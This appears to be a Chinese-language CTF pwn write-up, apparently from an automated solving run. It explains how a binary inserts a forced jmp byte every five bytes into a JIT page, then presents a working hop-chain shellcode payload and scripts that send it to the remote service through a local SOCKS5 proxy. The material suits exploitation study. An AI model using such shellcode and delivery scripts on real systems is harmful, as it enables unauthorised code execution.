---
title: mmap 自写代码 + 每 5 字节强制 E9：把跳转链当 hop，在 4 字节窗口里拼 getshell
category: pwn
source_run: run-0053
date: 2026-12-13
tags: [PWN, JIT, mmap, mprotect, jmp rel32, shellcode, 自写代码, getshell]
---

## 题目特征

题面只有一句「汇编高手来了！」、一个 `nc` 地址和一个 ELF 附件；平台分类可能写成 misc，
实际是 PWN。附件的关键指纹：

- `file`：ELF64、not stripped、**not PIE**（基址 `0x400000`）；`strings` 里同时有
  `cat /data/flag` 和 `%p\n`。
- 符号表有 `main` 和 `getshell`（本题 `getshell` 直接 `system("cat /data/flag")`）。
- `main` 干四件事：`mmap` 一页 RW、`printf("%p\n", page)`、从 stdin 每读 4 字节就写成
  `page[i]=0xE9` + 4 字节位移、最后 `mprotect(page, 0x1000, 5)` 并 `call page`。
- **没有栈溢出、没有格式化字符串**：输入的唯一去处是这页 JIT 代码；canary/RELRO 不参与。

看到「mmap 一页 + 打印地址 + call 该页」就应该往自写代码题想；看到「每 N 字节强制塞一个
跳转」则说明自由字节被切成了固定宽度的小窗口。

## 关键步骤

### 1. 把写入公式读出来

```
p = mmap(NULL, 0x1000, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
printf("%p\n", p);
q = p;
while (q < p + 0xffb) {
    read up to 4 bytes from stdin into q[1..4];
    if (4 bytes) { q[0] = 0xE9; q += 5; }      /* E9 = jmp rel32 */
}
mprotect(p, 0x1000, PROT_READ|PROT_EXEC);       /* prot=5，不是 7 */
call p;
```

- 第 `i` 个完整 4 字节组写到 `page + 5i + 1 .. 5i + 4`，`page + 5i` 固定是 `0xE9`。
- 输入的 4 字节就是这条 `jmp rel32` 的**位移**，不是指令。
- 读到 EOF 或 `0x0a` 结束；不足 4 字节的尾块不写 E9、也不推进 q。
- 上限 `p+0xffb`：819 个完整块，最多 3,276 字节输入。
- `mprotect` 的 prot 是 `5`（`R|X`）：页在执行前被**去掉写权限**。

### 2. 把强制 E9 当 hop，而不是障碍

代码页在 `0x7f..`，`getshell` 在 `0x4011f6`，相差远超 `E9 rel32` 的 ±2GB，所以不能让
某条 E9 直接跳过去。正确的用法是让每条 E9 只跳到**下一块的 4 字节数据窗**：

- 位移填 `1`：`page + 5i` 处的 `E9 01 00 00 00` 跳到 `page + 5i + 5 + 1 = page + 5i + 6`，
  正好是下一块的 `q[1]`，同时跳过了下一块开头的 `E9` 字节。
- 4 字节窗口里放最多 4 字节指令；执行完自然落入再下一块的 `E9`（偏移 `+10`），继续 hop。
- 于是 payload 是「位移块 + 代码块」交替：`01 00 00 00` 后面跟 4 字节代码，如此循环。

### 3. 在 4 字节窗口里拼目标地址

目标是 `eax = 0x004011f6`。每个窗口只装得下 2–3 条短指令：

| 窗口内容 | 指令 | 效果 |
|---|---|---|
| `31 C0` + `nop`×2 | `xor eax,eax` | eax=0 |
| `B0 40` + `nop`×2 | `mov al,0x40` | eax=0x40 |
| `C1 E0 08` + `nop` | `shl eax,8` | eax=0x4000 |
| `B0 11` + `nop`×2 | `mov al,0x11` | eax=0x4011 |
| `C1 E0 08` + `nop` | `shl eax,8` | eax=0x401100 |
| `B0 F6` + `nop`×2 | `mov al,0xf6` | eax=0x4011f6 |
| `FF E0` + `nop`×2 | `jmp rax` | 进 `getshell` |

等价的另一版：`xor eax,eax; mov ah,0x40; shl eax,8; or ax,0x11f6; jmp rax`，也能得到
`0x4011f6`，payload 更短（32 字节）。本 run 远程用的是 48 字节版本。

### 4. 拼 payload 并在本地验证

```python
import struct

def rec(code: bytes) -> bytes:
    """一个位移块 + 一个代码块。"""
    assert len(code) == 4 and b"\n" not in code
    return struct.pack("<i", 1) + code

payload = b"".join([
    rec(b"\x31\xc0\xb0\x40"),   # xor eax,eax ; mov al,0x40
    rec(b"\xc1\xe0\x08\x90"),   # shl eax,8 ; nop
    rec(b"\xb0\x11\x90\x90"),   # mov al,0x11 ; nop
    rec(b"\xc1\xe0\x08\x90"),   # shl eax,8 ; nop
    rec(b"\xb0\xf6\x90\x90"),   # mov al,0xf6 ; nop
    rec(b"\xff\xe0\x90\x90"),   # jmp rax
])
assert len(payload) % 4 == 0 and b"\n" not in payload
```

本地跑二进制，输出应当是「页地址 + `system` 执行的报错/结果」：

```
0x7f.........
cat: /data/flag: No such file or directory
rc=0
```

`rc=0` 且出现 `cat` 的报错，说明代码确实执行到了 `getshell`；本机没有 `/data/flag`，
这不是失败。

### 5. 打远程

先读掉 `%p` 那一行，再发送 `payload + b"\n"`：

```python
f = io.makefile("rb")
print(f.readline())          # 页地址，实际用不到
io.sendall(payload + b"\n")
print(io.recvrepeat(2))
```

如果 worker 直连 `nc` 超时，先确认出网方式；本题最终是走本机 SOCKS5
`127.0.0.1:7897` 打通的（见 `r405-ctfplus-egress-and-proxy`）。

## 可复用命令

```bash
file ./challenge
readelf -hW ./challenge | grep -E 'Type|Entry'
objdump -d -M intel ./challenge | sed -n '/<main>:/,/^$/p'
objdump -d -M intel ./challenge | sed -n '/<getshell>:/,/^$/p'
objdump -s -j .rodata ./challenge

# 生成 payload 并本地验证
python3 - > /tmp/p.bin <<'PY'
import struct
def rec(code):
    return struct.pack("<i", 1) + code
P = b"".join([
    rec(b"\x31\xc0\xb0\x40"), rec(b"\xc1\xe0\x08\x90"),
    rec(b"\xb0\x11\x90\x90"), rec(b"\xc1\xe0\x08\x90"),
    rec(b"\xb0\xf6\x90\x90"), rec(b"\xff\xe0\x90\x90"),
])
assert b"\n" not in P
import sys; sys.stdout.buffer.write(P)
PY
./challenge < /tmp/p.bin

# 远程：读 %p 行后发 payload + \n（pwn 可用 remote，或走 SOCKS5）
python3 - <<'PY'
import socket, struct
HOST, PORT = "<HOST>", 0
payload = open("/tmp/p.bin", "rb").read()
s = socket.create_connection(("127.0.0.1", 7897), timeout=5)   # SOCKS5
s.sendall(b"\x05\x01\x00"); assert s.recv(2) == b"\x05\x00"
h = HOST.encode()
s.sendall(b"\x05\x01\x00\x03" + bytes([len(h)]) + h + struct.pack(">H", PORT))
assert s.recv(10)[:2] == b"\x05\x00"
f = s.makefile("rb"); print("leak:", f.readline())
s.sendall(payload + b"\n")
s.settimeout(10)
try:
    while True:
        d = s.recv(65536)
        if not d: break
        print(d, end="")
except Exception:
    pass
PY
```

## 踩坑 / 失败路径

- **`mprotect` 的 prot 看错**：`prot=5` 是 `R|X`，不是 `RWX`。页在 `mprotect` 之后不可写；
  想把 stage2 `read` 回同一页会缺页。本题不需要写页——用寄存器拼地址即可。
- **想让 E9 直接跳 `0x4011f6`**：代码页在 `0x7f..`，`rel32` 的 ±2GB 够不到；必须用
  `mov al/shl eax` 拼进寄存器再 `jmp rax`。
- **payload 含 `0x0a`**：读取提前结束，链断在中间；发送前 `assert b"\n" not in payload`。
- **尾块不足 4 字节**：不会写 E9、也不会被执行；payload 必须 4 字节对齐，最后用 `\n` 结束。
- **依赖 `call page` 时的 `rdi/rsi`**：只保证 `rax=0`、`rdx=page`；其余是 `mprotect` 的残留，
  可能已被 libc clobber。
- **把打印出的页地址当必需**：payload 是位置无关的，泄漏只用于调试。
- **被 `flag_format` 误导**：平台声明可能是 `flag{...}`，实际服务返回 `UniCTF{...}`；以服务
  输出为准。
- **直连 `nc` 超时**：先查代理/出网，不要先怀疑题目。

相关方法：[[PWN-保护与利用链]]（保护判断与取旗；本题是其中「无栈溢出、纯 JIT 自写代码」的
一个分支）。
